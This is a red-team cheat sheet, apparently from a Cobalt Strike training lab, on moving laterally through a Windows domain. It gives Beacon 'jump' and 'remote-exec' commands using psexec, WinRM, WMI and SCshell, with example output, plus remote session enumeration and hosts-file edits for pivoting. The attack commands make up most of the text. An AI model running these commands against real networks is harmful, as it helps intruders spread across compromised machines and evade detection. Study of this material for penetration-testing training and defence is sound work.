
## Lateral Movement

> Can be done using 2 methods.\\
> Better OPSEC method is under

## jump

The jump command is a one-stop-shop for lateral movement, as it automates all the steps required to execute a new Beacon payload on a target.  This includes:
- Uploading a payload to the target.
- Remotely executing that payload.
- Connecting to the new Beacon session (in the case of P2P).
- Deleting the payload from the target.

```
Syntax: jump [exploit] [target] [listener]
beacon> jump

Beacon Remote Exploits
======================

    Exploit                   Arch  Description
    -------                   ----  -----------
    psexec                    x86   Use a service to run a Service EXE artifact
    psexec64                  x64   Use a service to run a Service EXE artifact
    psexec_psh                x86   Use a service to run a PowerShell one-liner
    winrm                     x86   Run a PowerShell script via WinRM
    winrm64                   x64   Run a PowerShell script via WinRM
```


## remote-exec

The remote-exec command is a broader capability for executing remote commands on a target, and requires the operator to carry out the individual steps outlined above to achieve lateral movement.

```
Syntax: remote-exec [method] [target] [command]
beacon> remote-exec

Beacon Remote Execute Methods
=============================

    Methods                         Description
    -------                         -----------
    psexec                          Remote execute via Service Control Manager
    winrm                           Remote execute via WinRM (PowerShell)
    wmi                             Remote execute via WMI
```

## Better OPSEC

```powershell
Import the SCshell.cna

beacon> jump scshell64 lon-ws-1 smb
```

### WINRM
> Check if the port is active

```powershell
netstat -ano | findstr 5985
```

> Perform the jump
> Beacons executed via WinRM will run in the context of the current or impersonated user. 
```powershell
beacon> jump winrm64 lon-ws-1 smb

beacon> jump psexec64 lon-ws-1 smb
```
> Can also be used for remote enumeration

```
beacon> remote-exec winrm lon-ws-1 net sessions
[*] Tasked beacon to run 'net sessions' on lon-ws-1 via WinRM

Computer               User name            Client Type       Opens Idle time

-------------------------------------------------------------------------------
\\10.10.120.101        rsteel                                     1 00:00:07
```

## Pivoting

- Add entries to your local **/etc/hosts** ADMIN POWERSHELL
```powershell
Add-Content -Path C:\Windows\System32\drivers\etc\hosts -Value '10.10.120.1 lon-dc-1'
Add-Content -Path C:\Windows\System32\drivers\etc\hosts -Value '10.10.120.10 lon-ws-1'
```
